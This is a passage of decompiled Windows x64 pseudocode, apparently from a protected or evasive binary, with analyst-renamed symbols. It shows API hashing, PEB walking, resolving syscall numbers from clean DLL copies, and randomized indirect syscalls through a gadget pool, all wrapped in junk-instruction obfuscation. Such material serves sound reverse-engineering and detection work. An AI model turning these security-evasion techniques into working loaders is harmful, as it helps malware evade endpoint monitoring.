    *(_BYTE *)(v435 + 8) = 32;
    *(_DWORD *)(v435 + 16) = 1780122670;
    *(_WORD *)(v435 + 20) = 66;
    *(_QWORD *)v435 = &unk_7FF61F98AEE0;
    BYTE8(v519) = 32;
    *(_QWORD *)&v519 = &unk_7FF61F98AEF0;
    LOBYTE(v520) = 0;
    *((_QWORD *)&v520 + 1) = v435;
    sub_7FF61F24DD60(v507, &v519);
LABEL_242:
    v223 = *(_OWORD *)&v507[8];
    v224 = *(_OWORD *)&v507[24];
    memset(&v507[8], 0, 32);
    *(_QWORD *)v527 = &unk_7FF61F98AF00;
    memset(&v527[8], 0, 32);
    v461 = v223;
    v462 = v224;
    v460 = (__int64)&unk_7FF61F98AF00;
    LOBYTE(v463) = 0;
    sub_7FF61F289F10(v527);
    sub_7FF61F21FAE0(v507);
    *(_QWORD *)&v519 = &unk_7FF61F98AEF0;
    if ( *((_QWORD *)&v520 + 1) )
      (***((void (__fastcall ****)(_QWORD, __int64))&v520 + 1))(*((_QWORD *)&v520 + 1), 1i64);
    goto LABEL_244;
  }
  v568 = v219 + v216 + 120;
  v221 = v457[0] + *(unsigned int *)(v457[0] + _RDI + 32);
  _R12 = 0i64;
  while ( 1 )
  {
    if ( *(_DWORD *)(v221 + 4 * _R12) )
    {
      v424 = (unsigned __int8 *)(v214 + *(unsigned int *)(v221 + 4 * _R12));
      v425 = sub_7FF61F871C40(v424);
      if ( v425 )
      {
        v427 = -1;
        if ( v425 != 1 )
        {
          v428 = v425 & 0xFFFFFFFFFFFFFFFEui64;
          do
          {
            _R8 = __ROL2__((_WORD)v424, 137);
            _ECX = dword_7FF61F992E40[*v424 ^ (unsigned __int8)v427] ^ (v427 >> 8);
            __asm { rcl     r8b, cl }
            v426 = dword_7FF61F992E40[v424[1] ^ (unsigned __int8)_ECX ^ 0xDE] ^ ((_ECX ^ 0xFEA1C0DE) >> 8);
            v427 = v426 ^ 0xFEA1C0DE;
            v424 += 2;
            v428 -= 2i64;
          }
          while ( v428 );
        }
        if ( (v425 & 1) != 0 )
          v426 = dword_7FF61F992E40[*v424 ^ (unsigned __int8)v427] ^ (v427 >> 8);
        if ( v426 == -748338397 )
          break;
      }
    }
    if ( ++_R12 == v220 )
      goto LABEL_536;
  }
  if ( (unsigned int)v220 <= (unsigned int)_R12 )
  {
LABEL_544:
    v439 = 0i64;
    goto LABEL_552;
  }
  v438 = *(unsigned int *)(v214
                         + *(unsigned int *)(v214 + _RDI + 28)
                         + 4i64
                         * *(unsigned __int16 *)(*(unsigned int *)(v214 + _RDI + 36) + v214 + 2i64 * (unsigned int)_R12));
  if ( (unsigned int)v438 >= (unsigned int)_RDI )
  {
    if ( (unsigned int)v438 >= (int)_RDI + *(_DWORD *)(v568 + 4) )
      goto LABEL_551;
    *(_QWORD *)v527 = v214;
    *(_QWORD *)&v527[8] = v568;
    v527[16] = 0;
    *(_DWORD *)&v527[20] = _R12;
    sub_7FF61F24E4F0(v456, &v460, v527);
  }
  else
  {
    if ( !(_DWORD)v438 )
      goto LABEL_544;
LABEL_551:
    v439 = v438 + v214;
LABEL_552:
    v460 = v439;
    LOBYTE(v463) = 1;
  }
LABEL_244:
  BYTE8(v497[2]) = v463;
  if ( (_BYTE)v463 == 1 )
  {
    v225 = (void *)v460;
  }
  else
  {
    v226 = v461;
    v227 = v462;
    v462 = 0i64;
    v461 = 0i64;
    *(_OWORD *)((char *)v497 + 8) = v226;
    *(_OWORD *)((char *)&v497[1] + 8) = v227;
    v225 = &unk_7FF61F98AF00;
  }
  *(_QWORD *)&v497[0] = v225;
  sub_7FF61F24DB10(&v460);
  if ( !BYTE8(v497[2]) )
  {
    v228 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v228 + 8) = 1;
    *(_DWORD *)(v228 + 16) = 1273154644;
    *(_WORD *)(v228 + 20) = 22;
    *(_QWORD *)v228 = &unk_7FF61F98AA70;
    v460 = v228;
    sub_7FF61F28A0E0((char *)v497 + 8, &v460);
    if ( v460 )
      (**(void (__fastcall ***)(__int64, __int64))v460)(v460, 1i64);
    v210 = *((_QWORD *)&v497[1] + 1);
    *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
    v211 = *((_QWORD *)&v497[0] + 1);
    *((_QWORD *)&_RDI + 1) = *(_QWORD *)&v497[1];
    *(_OWORD *)((char *)v497 + 8) = 0i64;
    v460 = (__int64)&unk_7FF61F98AF00;
    v461 = 0i64;
    v462 = 0i64;
    sub_7FF61F289F10(&v460);
    sub_7FF61F24DB10(v497);
LABEL_264:
    if ( v211 )
    {
      if ( v211 != *((_QWORD *)&_RDI + 1) )
      {
        *(_QWORD *)&_RDI = v211;
        do
        {
          if ( *(_QWORD *)_RDI )
            (***(void (__fastcall ****)(_QWORD, __int64))_RDI)(*(_QWORD *)_RDI, 1i64);
          *(_QWORD *)&_RDI = _RDI + 8;
        }
        while ( (_QWORD)_RDI != *((_QWORD *)&_RDI + 1) );
      }
      if ( (unsigned __int64)(v210 - v211) >= 0x1000 )
      {
        if ( (unsigned __int64)(v211 - 8 - *(_QWORD *)(v211 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v211 = *(_QWORD *)(v211 - 8);
      }
      sub_7FF61F55F4AC(v211);
    }
    DWORD2(_RDI) = 0;
    goto LABEL_275;
  }
  v82 = *(_QWORD *)&v497[0];
  sub_7FF61F24DB10(v497);
  if ( v82 )
    qword_7FF61FA5C690 = v82 ^ 0x57B13D1AE8C91977i64;
  DWORD2(_RDI) = 0;
LABEL_276:
  _R15 = *(_QWORD *)(v566 + 24);
  v568 = *(_QWORD *)(v480 + 8);
  v229 = sub_7FF61F55F470(32i64);
  _BitScanReverse64(&_RCX, v230);
  *(_QWORD *)(v229 + 8) = 0x100000001i64;
  *(_QWORD *)v229 = &unk_7FF61F98BA30;
  LOWORD(_RCX) = _RCX & 0xFFEF;
  ++BYTE1(_RCX);
  __asm { rcr     cx, 0ACh }
  *(_QWORD *)(v229 + 16) = sub_7FF61F28A2E0;
  UInt32 = v568;
  *(_QWORD *)(v229 + 24) = v568;
  if ( DWORD2(_RDI) )
  {
    _R12 = g_MT19937_StatePtr;
    if ( g_MT19937_StatePtr )
    {
      v233 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
      LODWORD(_RDI) = v233 - 1;
      if ( (_DWORD)v233 )
      {
        v237 = (unsigned int)v233;
        v238 = (unsigned int)v233
             * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
        if ( (unsigned int)_RDI >= (unsigned int)v238 && -(int)v233 % (unsigned int)v233 > (unsigned int)v238 )
        {
          v239 = -(int)v233 % (unsigned int)v233;
          do
            v238 = v237 * (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)_R12);
          while ( v239 > (unsigned int)v238 );
        }
        UInt32 = HIDWORD(v238);
      }
      else
      {
        UInt32 = (unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      }
      _R9 = v234 << UInt32;
      __asm { rcr     r9b, 20h }
      v236 = (__int64 (__fastcall **)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD))(g_SyscallGadgetPool_VecBegin + 8i64 * (int)UInt32);
    }
    else
    {
      v236 = (__int64 (__fastcall **)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD))g_SyscallGadgetPool_VecBegin;
    }
    v235 = (*v236)(UInt32, (unsigned int *)_R15, -1i64, &v559, 4096i64, 0i64, 0i64);
  }
  else
  {
    LODWORD(v454) = 4096;
    v235 = ((__int64 (__fastcall *)(__int64, unsigned __int64, __int64, __int64 *, void **, _DWORD, _DWORD))v82)(
             UInt32,
             _R15,
             -1i64,
             &v559,
             v454,
             0,
             0);
  }
  LODWORD(v241) = v235;
  if ( !_InterlockedDecrement((volatile signed __int32 *)(v229 + 8)) )
  {
    (**(void (__fastcall ***)(__int64))v229)(v229);
    if ( !_InterlockedDecrement((volatile signed __int32 *)(v229 + 12)) )
      (*(void (__fastcall **)(__int64))(*(_QWORD *)v229 + 8i64))(v229);
  }
  if ( (int)v241 < 0 )
  {
    v251 = sub_7FF61F55F470(32i64);
    *(_BYTE *)(v251 + 8) = 18;
    *(_DWORD *)(v251 + 16) = -1762063649;
    *(_WORD *)(v251 + 20) = 232;
    *(_QWORD *)v251 = &loc_7FF61F98AAB8;
    *(_DWORD *)(v251 + 24) = (_DWORD)v241;
    v527[8] = -123;
    *(_QWORD *)v527 = &unk_7FF61F993860;
    v527[16] = 2;
    *(_QWORD *)&v527[24] = v251;
    sub_7FF61F3E6B90(&v460, v527);
    v252 = v461;
    v253 = v462;
    v462 = 0i64;
    v461 = 0i64;
    *(_OWORD *)((char *)v497 + 8) = v252;
    *(_OWORD *)((char *)&v497[1] + 8) = v253;
    *(_QWORD *)&v497[0] = &unk_7FF61F993858;
    BYTE8(v497[2]) = 0;
    v460 = (__int64)&unk_7FF61F98AA68;
    if ( *(_QWORD *)&v527[24] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v527[24])(*(_QWORD *)&v527[24], 1i64);
    goto LABEL_307;
  }
  v568 = v559;
  v242 = sub_7FF61F55F470(32i64);
  *(_QWORD *)(v242 + 8) = 0x100000001i64;
  _R8 >>= 7;
  __asm { rcr     r8b, 0A3h }
  *(_QWORD *)v242 = &unk_7FF61F98BA30;
  _RCX = sub_7FF61F28A2E0;
  *(_QWORD *)(v242 + 16) = sub_7FF61F28A2E0;
  v245 = v568;
  *(_QWORD *)(v242 + 24) = v568;
  _DL = 5;
  __asm { rcl     dl, cl }
  v248 = v566;
  LOBYTE(_RCX) = *(_BYTE *)(v566 + 104);
  *(_QWORD *)(v566 + 80) = v245;
  if ( (_BYTE)_RCX != 1 )
  {
    *(_QWORD *)(v248 + 88) = v242;
    *(_DWORD *)(v248 + 96) = 4096;
    *(_BYTE *)(v248 + 104) = 1;
LABEL_304:
    v497[0] = 0i64;
    goto LABEL_305;
  }
  v241 = *(volatile signed __int32 **)(v248 + 88);
  *(_QWORD *)(v248 + 88) = v242;
  if ( !v241 )
  {
    *(_DWORD *)(v248 + 96) = 4096;
    goto LABEL_304;
  }
  if ( !_InterlockedDecrement(v241 + 2) )
  {
    (**(void (__fastcall ***)(volatile signed __int32 *))v241)(v241);
    if ( !_InterlockedDecrement(v241 + 3) )
      (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v241 + 8i64))(v241);
  }
  v242 = *(_QWORD *)(v566 + 88);
  *(_DWORD *)(v566 + 96) = 4096;
  v497[0] = 0i64;
  if ( !v242 )
  {
    v249 = 0i64;
    v250 = v566;
    goto LABEL_306;
  }
LABEL_305:
  _InterlockedIncrement((volatile signed __int32 *)(v242 + 8));
  v250 = v566;
  LOBYTE(v241) = (_BYTE)v241 << v566;
  v249 = *(_QWORD *)(v566 + 88);
  _BX = (unsigned __int16)v241 & 0xFEFF;
  __asm { rcr     bx, 3Bh }
LABEL_306:
  *(_QWORD *)&v497[0] = *(_QWORD *)(v250 + 80);
  *((_QWORD *)&v497[0] + 1) = v249;
  BYTE8(v497[2]) = 1;
LABEL_307:
  _RBX = (volatile signed __int32 *)*((_QWORD *)&v480 + 1);
  if ( *((_QWORD *)&v480 + 1) )
  {
    if ( !_InterlockedDecrement((volatile signed __int32 *)(*((_QWORD *)&v480 + 1) + 8i64)) )
    {
      (**(void (__fastcall ***)(volatile signed __int32 *))_RBX)(_RBX);
      if ( !_InterlockedDecrement(_RBX + 3) )
        (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)_RBX + 8i64))(_RBX);
    }
  }
LABEL_311:
  BYTE8(v504[2]) = BYTE8(v497[2]);
  if ( (BYTE8(v497[2]) & 1) != 0 )
  {
    v30 = *((_QWORD *)&v497[0] + 1);
    v41 = *(void **)&v497[0];
    goto LABEL_313;
  }
  v255 = v497[1];
  v256 = *(_QWORD *)&v497[2];
  *(_OWORD *)((char *)&v497[1] + 8) = 0i64;
  v30 = *((_QWORD *)&v497[0] + 1);
  *(_OWORD *)((char *)v497 + 8) = 0i64;
  v504[1] = v255;
  *(_QWORD *)&v504[2] = v256;
  v41 = &unk_7FF61F993858;
LABEL_315:
  *(_QWORD *)&v504[0] = v41;
  *((_QWORD *)&v504[0] + 1) = v30;
  sub_7FF61F380A00(v497);
  if ( !BYTE8(v504[2]) )
  {
    v273 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v273 + 8) = 1;
    __asm { rcr     dx, 0B9h }
    *(_DWORD *)(v273 + 16) = -1762063649;
    *(_WORD *)(v273 + 20) = 263;
    *(_QWORD *)v273 = &unk_7FF61F98AA70;
    *(_QWORD *)&v497[0] = v273;
    if ( *(_QWORD *)&v504[1] == *((_QWORD *)&v504[1] + 1) )
    {
      sub_7FF61F225570((char *)v504 + 8, *(_QWORD *)&v504[1], v497);
    }
    else
    {
      *(_QWORD *)&v497[0] = 0i64;
      **(_QWORD **)&v504[1] = v273;
      *(_QWORD *)&v504[1] += 8i64;
    }
    if ( *(_QWORD *)&v497[0] )
      (***(void (__fastcall ****)(_QWORD, __int64))&v497[0])(*(_QWORD *)&v497[0], 1i64);
    v257 = *((_QWORD *)&v504[1] + 1);
    _R15 = *(_QWORD *)&v504[2];
    _R12 = *((_QWORD *)&v504[0] + 1);
    v258 = *(_DWORD **)&v504[1];
    memset((char *)v504 + 8, 0, 32);
    sub_7FF61F380A00(v504);
    v496 = 0;
    v11 = 0;
    goto LABEL_494;
  }
  v257 = *(_QWORD *)&v504[0];
  v459 = v504[0];
  v504[0] = 0i64;
  sub_7FF61F380A00(v504);
  v564 = 0;
  memset(v504, 0, sizeof(v504));
  v258 = (_DWORD *)BYTE4(g_SSN_NtQueryInformationProcess_ACTIVE);
  if ( BYTE4(g_SSN_NtQueryInformationProcess_ACTIVE) != 1 )
  {
    DWORD2(_RDI) = Exens_ResolveSSN_FromCleanDiskOrKnownDlls(793603210, -1393533267);
    if ( !DWORD2(_RDI) )
      goto LABEL_322;
LABEL_327:
    if ( ((unsigned __int8)v258 & 1) == 0 )
    {
      LODWORD(_RDI) = 356440083 * *(_DWORD *)off_7FF61FA4CE78(0x719FA9CFE77CC3FCi64, 0x77F10D0A58ADF1FBi64, v497);
      v275 = (_DWORD *)off_7FF61FA4CE88(0x98D1431B4E9FCECBui64, 0x6FD10D1ACC978357i64, v497);
      __asm { rcr     dl, 0A8h }
      v277 = 1511689537 * *v275;
      LOBYTE(v275) = _RDI - 31 * (((int)_RDI - 516788849) / 0x1Fu) - 113;
      _RBX = -249947494i64;
      _BitScanReverse((unsigned __int16 *)&_RBX, v277);
      BYTE1(_RBX) += v2 + 0x80;
      _R8D = v277 << ((_BYTE)v275 + 1);
      _CL = ((_BYTE)v275 + 1) ^ 0xA7;
      __asm { rcl     bx, cl }
      _CL = ~(_BYTE)v275;
      _RBX = _RBX << ~(_BYTE)v275;
      __asm { rcl     bl, cl }
      v283 = _R8D | (v277 >> ~(_BYTE)v275);
      LOBYTE(_R8D) = v284 & (_R8D - (((unsigned __int128)(3435973837i64 * (__int128)v283) >> 64 != 0) + 52)) ^ 0x14;
      _ECX = (unsigned int)v283 % 0xA;
      __asm { rcr     r8b, cl }
      v286 = (unsigned int)v283 % 0xA + 102;
      _R12 = 101i64;
      if ( (unsigned int)v283 % 0xA == 9 )
        v286 = 101i64;
      v287 = ((__int64 (__fastcall **)(_QWORD, __int64, _OWORD *))qword_7FF61FA4C638)[v286](
               (unsigned int)v283 ^ (DWORD2(_RDI) - (_DWORD)_RDI + 2113058256),
               v283,
               v497);
      v288 = (unsigned int)(-1706698710 - _RDI);
      v289 = v288 + v287;
      v290 = (unsigned int)v288 % 0xA + 102;
      if ( (unsigned int)v288 % 0xA == 9 )
        v290 = 101i64;
      g_SSN_NtQueryInformationProcess_ACTIVE = (-1965096744 - (_DWORD)_RDI) ^ (unsigned int)((__int64 (__fastcall **)(_QWORD, __int64, _OWORD *))qword_7FF61FA4C638)[v290](
                                                                                              v289,
                                                                                              v288,
                                                                                              v497) | 0x100000000i64;
    }
    _R15 = g_MT19937_StatePtr;
    if ( g_MT19937_StatePtr )
    {
      LOWORD(_R12) = 12833;
      v291 = (unsigned __int64)(g_SyscallGadgetPool_VecEnd - g_SyscallGadgetPool_VecBegin) >> 3;
      __asm { rcr     r12d, 1Bh }
      _R12 = (unsigned int)(v291 - 1);
      if ( (_DWORD)v291 )
      {
        LOBYTE(_RDI) = v291;
        v295 = (unsigned int)v291
             * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
        if ( (unsigned int)_R12 >= (unsigned int)v295 )
        {
          v296 = -(int)v291 % (unsigned int)v291;
          if ( v296 > (unsigned int)v295 )
          {
            _R12 = v296;
            do
              v295 = (unsigned int)v291 * (unsigned __int64)(unsigned int)Exens_MT19937_NextUInt32((unsigned int *)_R15);
            while ( (unsigned int)_R12 > (unsigned int)v295 );
          }
        }
        v293 = HIDWORD(v295);
      }
      else
      {
        LODWORD(v293) = Exens_MT19937_NextUInt32((unsigned int *)g_MT19937_StatePtr);
      }
      v294 = (__int64 (__fastcall **)(int *, _QWORD, __int128 *, __int64, int *))(g_SyscallGadgetPool_VecBegin
                                                                                + 8i64 * (int)v293);
    }
    else
    {
      v294 = (__int64 (__fastcall **)(int *, _QWORD, __int128 *, __int64, int *))g_SyscallGadgetPool_VecBegin;
    }
    v297 = (*v294)(&v564, 0i64, v504, 48i64, &v564);
    goto LABEL_484;
  }
  _EDI = g_SSN_NtQueryInformationProcess_ACTIVE;
  DWORD2(_RDI) = 356440083 * *(_DWORD *)off_7FF61FA4CE78(0x719FA9CFE77CC3FCi64, 0x77F10D0A58ADF1FBi64, v497);
  __asm { rcl     ebx, 12h }
  _RCX = _EDI ^ (unsigned int)(-1965096744 - DWORD2(_RDI));
  v262 = -1706698710 - DWORD2(_RDI);
  __asm { rcl     di, cl }
  _R8 = (unsigned int)(v263 - v264);
  LODWORD(_RDI) = (unsigned int)_RDI >> _RCX;
  LOWORD(_RDI) = (unsigned __int16)_RDI >> _RCX;
  BYTE1(_R8) ^= 2u;
  LOBYTE(_R8) = _RDI;
  __asm { rcr     r8, 98h }
  v266 = (-1706698710 - DWORD2(_RDI)) % 0xAu;
  LOBYTE(_RDI) = 0;
  LOWORD(_RDI) = _byteswap_ulong(_RDI);
  __asm { rcr     di, 1Ah }
  v267 = v266 - 7;
  if ( v266 < 7 )
    v267 = v266 + 3;
  *(_QWORD *)&_RDI = &unk_7FF61FA4CAD8;
  v268 = (*((__int64 (__fastcall **)(__int64, _QWORD, _OWORD *))&unk_7FF61FA4CAD8 + v267 + 101))(_RCX, v262, v497);
  v269 = 1511689537 * *(_DWORD *)off_7FF61FA4CE88(0x98D1431B4E9FCECBui64, 0x6FD10D1ACC978357i64, v497);
  _R15 = v268 - v262;
  v270 = (v269 << ((DWORD2(_RDI) - 516788849) % 0x1Fu + 1)) | (v269 >> ~((DWORD2(_RDI) - 516788849) % 0x1Fu));
  v271 = v270 % 0xA - 7;
  if ( v270 % 0xA < 7 )
    v271 = v270 % 0xA + 3;
  _R12 = (*((unsigned int (__fastcall **)(_QWORD, _QWORD, _OWORD *))&unk_7FF61FA4CAD8 + v271 + 101))(
           (unsigned int)_R15,
           v270,
           v497) ^ v270;
  DWORD2(_RDI) = _R12 + DWORD2(_RDI) - 2113058256;
  if ( DWORD2(_RDI) )
    goto LABEL_327;
LABEL_322:
  if ( qword_7FF61FA5BB30 )
  {
    v272 = (__int64 (__fastcall *)(__int64, _QWORD, __int128 *, __int64, int *))(qword_7FF61FA5BB30 ^ 0x57B13D1AE8C91977i64);
    goto LABEL_483;
  }
  *((_QWORD *)&_RDI + 1) = NtCurrentPeb()->Ldr;
  LOBYTE(_RDI) = BYTE8(_RDI) + 32;
  v298 = *(_QWORD *)(*((_QWORD *)&_RDI + 1) + 32i64);
  sub_7FF61F871010(v507, v298 - 16, 152i64);
  sub_7FF61F871010(&v519, *((_QWORD *)&_RDI + 1) + 16i64, 152i64);
  *((_QWORD *)&v497[0] + 1) = v298;
  sub_7FF61F871010(&v497[1], v507, 152i64);
  v499 = 1;
  v500 = *((_QWORD *)&_RDI + 1) + 32i64;
  sub_7FF61F871010(v501, &v519, 152i64);
  v502 = 1;
  v503[0] = 0;
  sub_7FF62029E9C5(0i64, v503, 0i64);
  sub_7FF61F871010(&v460, v497, 352i64);
  v478 = v503[0];
  __asm { rcl     dil, cl }
  ++_CL;
  v455 = v460;
  __asm { rcl     r12b, cl }
  v554 = *((_QWORD *)&v461 + 1);
  v301 = v461;
  v302 = *((_QWORD *)&v462 + 1);
  v555 = v462;
  v497[0] = v463;
  v497[1] = v464;
  v497[2] = v465;
  v498 = v466;
  LODWORD(_RDI) = v467;
  v567[0] = v468;
  LOWORD(v567[1]) = v469;
  v562 = v470;
  *(_OWORD *)&v507[32] = v473;
  *(_OWORD *)&v507[16] = v472;
  *(_OWORD *)v507 = v471;
  LOWORD(_R12) = __ROR2__((unsigned __int8)(v468 & (*((__int64 *)&v462 + 1) >> 63)) ^ 1, 4 * v303);
  _CL = (4 * v303) | 0xAF;
  __asm { rcl     r12d, cl }
  v306 = v474;
  *(_DWORD *)((char *)v479 + 3) = *(_DWORD *)((char *)v475 + 3);
  v479[0] = v475[0];
  _R12 = v476;
  _R15 = v477;
  v258 = dword_7FF61F992E40;
  v570 = v477;
  while ( 2 )
  {
    v560 = v302;
    v569 = _R15 & (v301 != _R12);
    v511 = (unsigned __int16)_RDI;
    v561 = (unsigned __int16)_RDI >> 1;
    v518 = (unsigned __int16)_RDI & 0xFFFE;
    LODWORD(v568) = _RDI;
LABEL_350:
    if ( (v306 & 1) == 0 )
    {
      if ( !v569 )
      {
LABEL_463:
        v380 = 1;
        goto LABEL_465;
      }
      v510 = 0;
      v311 = 7i64;
      v312 = 0i64;
      v313 = 0i64;
      v314 = 0i64;
      goto LABEL_367;
    }
    if ( v301 == _R12 )
      goto LABEL_463;
    v510 = 0;
    v521 = 0;
    if ( (unsigned __int16)_RDI >= 2u )
    {
      v556 = 0i64;
      *(_QWORD *)&v557 = 0i64;
      *((_QWORD *)&v557 + 1) = 7i64;
      if ( (unsigned __int16)_RDI <= 0xFu )
      {
        LOBYTE(v482) = v306;
        v377 = _RDI;
        *(_QWORD *)&_RDI = v561;
        *(_QWORD *)&v557 = v561;
        *((_QWORD *)&_RDI + 1) = &v556;
        sub_7FF61F8716B0(&v556, 0i64);
        *((_WORD *)&v556 + _RDI) = 0;
        LOWORD(_RDI) = v377;
        v306 = (unsigned __int8)v482;
        if ( *((_QWORD *)&v557 + 1) < 8ui64 )
          goto LABEL_359;
      }
      else
      {
        *((_QWORD *)&_RDI + 1) = &v556;
        sub_7FF61F220190((unsigned int)&v556, v561, (_DWORD)v299, v561, 0);
        if ( *((_QWORD *)&v557 + 1) < 8ui64 )
        {
LABEL_359:
          sub_7FF61F871010(*((_QWORD *)&_RDI + 1), v562, v511);
          v309 = *((_QWORD *)&v556 + 1);
          v308 = (void *)v556;
          v307 = *((_QWORD *)&v557 + 1);
          v310 = v557;
          goto LABEL_360;
        }
      }
      *((_QWORD *)&_RDI + 1) = v556;
      goto LABEL_359;
    }
    v307 = 7i64;
    v308 = 0i64;
    v309 = 0i64;
    v310 = 0i64;
LABEL_360:
    v549 = v308;
    v550 = v309;
    v551 = v310;
    v552 = v307;
    v553 = 1;
    sub_7FF61F24DE70(&v519, &v549);
    if ( v553 == 1 && v552 >= 8 )
    {
      v315 = v549;
      if ( 2 * v552 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)v549 - *((_QWORD *)v549 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v315 = (void *)*((_QWORD *)v549 - 1);
      }
      sub_7FF61F55F4AC(v315);
    }
    v313 = *((_QWORD *)&v519 + 1);
    v312 = v519;
    v311 = *((_QWORD *)&v520 + 1);
    v314 = v520;
LABEL_367:
    v542 = v312;
    v543 = v313;
    v544 = v314;
    v545 = v311;
    v546 = 1;
    sub_7FF61F24DE70(&v508, &v542);
    if ( v546 == 1 && v545 >= 8 )
    {
      v317 = v542;
      if ( 2 * v545 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v542 - 8 - *(_QWORD *)(v542 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v317 = *(_QWORD *)(v542 - 8);
      }
      sub_7FF61F55F4AC(v317);
    }
    v526 = v509;
    v525 = v508;
    v318 = &v525;
    if ( *((_QWORD *)&v509 + 1) >= 8ui64 )
    {
      v318 = (__int128 *)v525;
      __asm { rcl     r15w, cl }
    }
    _R15 = v306;
    if ( (_QWORD)v526 )
    {
      v320 = (__int128 *)((char *)v318 + 2 * v526);
      v321 = v318;
      do
      {
        *(_WORD *)v321 = sub_7FF61F842EE4(*(unsigned __int16 *)v318);
        v318 = (__int128 *)((char *)v318 + 2);
        v321 = (__int128 *)((char *)v321 + 2);
      }
      while ( v318 != v320 );
      _CX = v526;
      LOWORD(_RDI) = v568;
      v306 = _R15;
      if ( (_QWORD)v526 )
      {
        v322 = *((_QWORD *)&v526 + 1);
        v323 = &v525;
        if ( *((_QWORD *)&v526 + 1) >= 8ui64 )
          v323 = (__int128 *)v525;
        LODWORD(v299) = -1;
        v324 = 0i64;
        do
        {
          v325 = *((unsigned __int16 *)v323 + v324);
          v326 = dword_7FF61F992E40[(unsigned __int8)(v325 ^ (unsigned __int8)v299)] ^ ((unsigned int)v299 >> 8) ^ 0xFEA1C0DE;
          v327 = dword_7FF61F992E40[(v325 >> 8) ^ (unsigned __int8)v326] ^ (v326 >> 8);
          LODWORD(v299) = v327 ^ 0xFEA1C0DE;
          ++v324;
        }
        while ( (_QWORD)v526 != v324 );
        if ( v327 == 656884054 )
        {
          __asm { rcl     ch, cl }
          v492 = v498;
          v491 = v497[2];
          v490 = v497[1];
          v489 = v497[0];
          v329 = (((unsigned __int16)v318 & (unsigned __int16)~(1 << ((unsigned __int8)dword_7FF61F992E40 & 0xF))) << 10) | 0x1233;
          LOBYTE(v329) = v329 - 124;
          v563[0] = v567[0];
          _RCX = LOWORD(v567[1]);
          LOWORD(v563[1]) = v567[1];
          __asm { rcr     rcx, cl }
          v486 = *(_OWORD *)v507;
          _SI = v329 - (__CFSHL__(_RCX, 21) + 11839);
          LOBYTE(_SI) = 0;
          v487 = *(_OWORD *)&v507[16];
          v488 = *(_OWORD *)&v507[32];
          __asm { rcl     si, 0A3h }
          *(_DWORD *)((char *)&v559 + 3) = *(_DWORD *)((char *)v479 + 3);
          LODWORD(v559) = v479[0];
          DWORD2(_RDI) = 1;
          v512 = v562;
          LOWORD(v513) = v568;
          LOBYTE(_RCX) = v301 - 1;
          v514 = v301;
          __asm { rcr     cl, 34h }
          v515 = v554;
          v516 = v555;
          v517 = v560;
          if ( *((_QWORD *)&v526 + 1) < 8ui64 )
            goto LABEL_456;
          goto LABEL_452;
        }
      }
    }
    v558 = 0;
    v510 = 0;
    if ( (v306 & 1) == 0 )
    {
      v339 = 7i64;
      v340 = 0i64;
      v341 = 0i64;
      v342 = 0i64;
      goto LABEL_401;
    }
    v521 = 0;
    v333 = &v522;
    if ( (unsigned __int16)_RDI >= 2u )
    {
      v522 = 0i64;
      v523 = 0i64;
      v524 = 7i64;
      if ( (unsigned __int16)_RDI <= 0xFu )
      {
        _RDI = v561;
        v523 = v561;
        __asm { rcr     cx, cl }
        sub_7FF61F8716B0(&v522, 0i64);
        *((_WORD *)&v522 + _RDI) = 0;
        __asm { rcl     di, 9Ah }
        if ( v524 < 8 )
          goto LABEL_393;
      }
      else
      {
        sub_7FF61F220190((unsigned int)&v522, v561, (_DWORD)v299, v561, 0);
        if ( v524 < 8 )
        {
LABEL_393:
          sub_7FF61F871010(v333, v562, v511);
          v337 = *((_QWORD *)&v522 + 1);
          _RCX = (void *)v522;
          v338 = v523;
          v334 = v524;
          goto LABEL_394;
        }
      }
      v333 = (__int128 *)v522;
      goto LABEL_393;
    }
    v334 = 7i64;
    _RCX = 0i64;
    __asm { rcl     dil, cl }
    v337 = 0i64;
    v338 = 0i64;
LABEL_394:
    v549 = _RCX;
    v550 = v337;
    v551 = v338;
    v552 = v334;
    v553 = 1;
    sub_7FF61F24DE70(&v519, &v549);
    if ( v553 == 1 && v552 >= 8 )
    {
      v343 = v549;
      if ( 2 * v552 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)v549 - *((_QWORD *)v549 - 1) - 8 >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v343 = (void *)*((_QWORD *)v549 - 1);
      }
      sub_7FF61F55F4AC(v343);
    }
    v340 = v519;
    __rdtsc();
    v341 = *((_QWORD *)&v519 + 1);
    v339 = *((_QWORD *)&v520 + 1);
    v342 = v520;
LABEL_401:
    v542 = v340;
    v543 = v341;
    v544 = v342;
    v545 = v339;
    v546 = 1;
    sub_7FF61F24DE70(&v508, &v542);
    if ( v546 == 1 && v545 >= 8 )
    {
      v345 = v542;
      if ( 2 * v545 + 2 >= 0x1000 )
      {
        if ( (unsigned __int64)(v542 - 8 - *(_QWORD *)(v542 - 8)) >= 0x20 )
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        v345 = *(_QWORD *)(v542 - 8);
      }
      sub_7FF61F55F4AC(v345);
    }
    v520 = v509;
    v519 = v508;
    if ( !(_QWORD)v509 )
      goto LABEL_411;
    v346 = &v519;
    if ( *((_QWORD *)&v520 + 1) >= 8ui64 )
